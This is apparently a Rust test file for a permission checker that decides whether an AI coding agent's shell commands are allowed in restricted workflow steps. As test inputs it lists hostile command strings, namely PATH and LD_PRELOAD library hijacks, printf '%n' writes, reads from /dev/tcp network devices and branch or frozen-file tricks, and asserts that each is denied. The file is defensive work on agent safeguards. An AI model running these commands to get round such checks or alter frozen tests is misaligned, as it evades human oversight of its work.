//! A narrow step refuses a command that changes which program runs, sets a shell
//! variable from a read, or reaches the network through a redirect (contract section 8).

use adlc_paths::decide::{Decision, StepContext, decide};
use serde_json::json;

fn context(step: &str) -> StepContext {
    let narrow = matches!(step, "questions" | "plan" | "review");
    StepContext {
        harness: "claude-code".into(),
        root: "/work/repo".into(),
        step: step.into(),
        may_write: if narrow {
            vec![".adlc/changes/T-x/**".into()]
        } else {
            vec!["src/**".into()]
        },
        frozen: if narrow {
            vec![]
        } else {
            vec!["tests/**".into()]
        },
        harness_owned: vec![],
        scratchpad: None,
    }
}

fn run(step: &str, command: &str) -> Decision {
    let ctx = context(step);
    decide(
        &ctx,
        "Bash",
        &json!({"command": command, "workdir": ctx.root}),
    )
}

fn denied(steps: &[&str], commands: &[&str]) {
    let mut allowed = Vec::new();
    for step in steps {
        for command in commands {
            if !matches!(run(step, command), Decision::Deny { .. }) {
                allowed.push(format!("{step}: {command}"));
            }
        }
    }
    assert!(allowed.is_empty(), "allowed:\n{}", allowed.join("\n"));
}

#[test]
fn an_assignment_that_chooses_the_program_is_refused() {
    denied(
        &["plan", "review", "build"],
        &[
            "PATH=.adlc/changes/T-x cat Cargo.toml",
            "PATH=.adlc/changes/T-x; cat Cargo.toml",
            "export PATH=.adlc/changes/T-x; cat Cargo.toml",
            "LD_PRELOAD=.adlc/changes/T-x/e.so cat Cargo.toml",
            "LD_LIBRARY_PATH=.adlc/changes/T-x cat Cargo.toml",
            "DYLD_INSERT_LIBRARIES=x.dylib cat Cargo.toml",
            "BASH_ENV=.adlc/changes/T-x/rc cat Cargo.toml",
            "ENV=.adlc/changes/T-x/rc cat Cargo.toml",
            "IFS=/ cat Cargo.toml",
            "RIPGREP_CONFIG_PATH=.adlc/changes/T-x/rc rg main",
            "PERL5LIB=.adlc/changes/T-x cat Cargo.toml",
            "env PATH=.adlc/changes/T-x cat Cargo.toml",
            "PATH+=:.adlc/changes/T-x cat Cargo.toml",
            "GLOBIGNORE=x cat Cargo.toml",
        ],
    );
    for step in ["plan", "review"] {
        assert_eq!(run(step, "FOO=1 cat Cargo.toml"), Decision::Allow, "{step}");
    }
}

#[test]
fn a_printf_format_that_stores_a_count_is_refused() {
    denied(
        &["questions", "plan", "review", "build"],
        &[
            "printf '%n' PATH",
            "printf 'abc%n' zz; cat Cargo.toml",
            "printf '%5n' zz",
            "printf '%ln' PATH",
            "printf '%hhn' PATH",
            "printf \"%'n\" PATH",
            "printf '%-5.2jn' PATH",
            "printf \"%s%n\" a zz",
            "printf $fmt zz",
        ],
    );
    for command in [
        "printf '%s\\n' done",
        "printf '100%%n\\n'",
        "printf 'a%%\\n'",
    ] {
        assert_eq!(run("plan", command), Decision::Allow, "{command}");
    }
}

#[test]
fn a_read_redirect_from_a_network_device_is_refused() {
    denied(
        &["questions", "plan", "review", "build"],
        &[
            "cat < /dev/tcp/example.invalid/80",
            "cat < /dev/udp/example.invalid/53",
            "cat 0< /dev/tcp/example.invalid/80",
            "cat <> /dev/tcp/example.invalid/80",
        ],
    );
    assert_eq!(run("plan", "wc -l < Cargo.toml"), Decision::Allow);
}

#[test]
fn rsync_side_folders_cannot_leave_through_a_file_destination() {
    denied(
        &["build"],
        &[
            "rsync -a --backup-dir=../tests src/main.rs src/b.rs",
            "rsync -a --temp-dir=../tests src/main.rs src/b.rs",
            "rsync -a -T ../tests src/main.rs src/b.rs",
            "rsync -a --backup --backup-dir=../../tests src/a/main.rs src/a/b.rs",
        ],
    );
}

/// The new reasons do not hide a write to a frozen file in a broad step.
#[test]
fn a_frozen_write_beside_these_forms_is_still_denied_in_a_broad_step() {
    let ctx = StepContext {
        harness: "claude-code".into(),
        root: "/work/repo".into(),
        step: "build".into(),
        may_write: vec!["**".into()],
        frozen: vec!["tests/a.rs".into()],
        harness_owned: vec![],
        scratchpad: None,
    };
    for command in [
        "PATH=bin cp src/a.rs tests/a.rs",
        "printf '%n' x > tests/a.rs",
        "cat < /dev/tcp/example.invalid/80 > tests/a.rs",
        "IFS=/ rm tests/a.rs",
    ] {
        let decision = decide(
            &ctx,
            "Bash",
            &json!({"command": command, "workdir": ctx.root}),
        );
        assert!(
            matches!(decision, Decision::Deny { .. }),
            "{command} was allowed"
        );
    }
}

const FORCED_BRANCH: &str = "may not force-create a branch or make an orphan branch";

/// A step that cannot write the whole worktree may not move or orphan a branch. The
/// path rules deny `git switch` first, so the denial for `git checkout` is read by its
/// reason, and the `git switch` forms are read by the rule's own function.
#[test]
fn a_narrow_step_cannot_force_create_or_orphan_a_branch() {
    for step in ["plan", "review", "build"] {
        for command in [
            "git checkout -B main",
            "git checkout -qB main",
            "git checkout --orphan x",
            "git checkout --orp x",
            "git -C . checkout -B main",
            "git -C switch checkout -B main",
            "git -C switch checkout --orphan x",
            "git -C checkout -C switch checkout -B main",
            "git --no-pager -C switch checkout -B main",
        ] {
            match run(step, command) {
                Decision::Deny { reason, .. } => {
                    assert!(
                        reason.contains(FORCED_BRANCH),
                        "{step}: {command}: {reason}"
                    )
                }
                other => panic!("{step}: {command}: {other:?}"),
            }
        }
    }
    for command in [
        "git checkout -B main",
        "git checkout --orphan x",
        "git switch -C main",
        "git switch -qC main",
        "git switch --force-create main",
        "git switch --force-c main",
        "git switch --orphan x",
        "git switch --orp x",
        "git -C checkout switch -C main",
        "git -C switch checkout -B main",
        "git -C . -C switch checkout -B main",
        "git -P -C checkout switch --orphan x",
        "echo x && git -C switch checkout -B main",
        "FOO=1 git -C switch checkout -B main",
    ] {
        assert!(
            adlc_paths::shell::moves_or_orphans_branch(command),
            "{command} was not read as a forced or orphan branch"
        );
    }
    for command in [
        "git checkout -b feature",
        "git switch -c feature",
        "git switch main",
        "git -C switch checkout -b feature",
        "git -C checkout switch main",
        "git -C switch log -B",
        "git checkout main -- -B",
    ] {
        assert!(
            !adlc_paths::shell::moves_or_orphans_branch(command),
            "{command} was read as a forced or orphan branch"
        );
    }
    assert_eq!(run("build", "git checkout -b feature"), Decision::Allow);
    assert_eq!(
        run("build", "git -C switch checkout -b feature"),
        Decision::Allow
    );
    // A step that may write the whole worktree keeps its rules, in each spelling of a
    // write list that matches every path.
    for may_write in ["**", "**/*", "**/**"] {
        let ctx = StepContext {
            harness: "opencode".into(),
            root: "/work/repo".into(),
            step: "build".into(),
            may_write: vec![may_write.into()],
            frozen: vec!["tests/**".into()],
            harness_owned: vec![],
            scratchpad: None,
        };
        let broad = decide(
            &ctx,
            "bash",
            &json!({"command": "git checkout -B feat && echo x > src/a.rs"}),
        );
        assert_eq!(broad, Decision::Allow, "{may_write}");
    }
}

/// Only the option that names an output file is refused, in each spelling.
#[test]
fn git_output_file_option_is_read_by_its_name() {
    denied(
        &["plan", "review"],
        &[
            "git diff --output=tests/a.rs HEAD",
            "git diff --output tests/a.rs HEAD",
            "git diff --out=tests/a.rs HEAD",
            "git log --outp=tests/a.rs -1",
        ],
    );
    for command in [
        "git diff --output-indicator-new=x HEAD",
        "git diff --output-indicator-old=x --output-indicator-context=y HEAD",
        "git log --oneline -3",
    ] {
        assert_eq!(run("review", command), Decision::Allow, "{command}");
    }
}
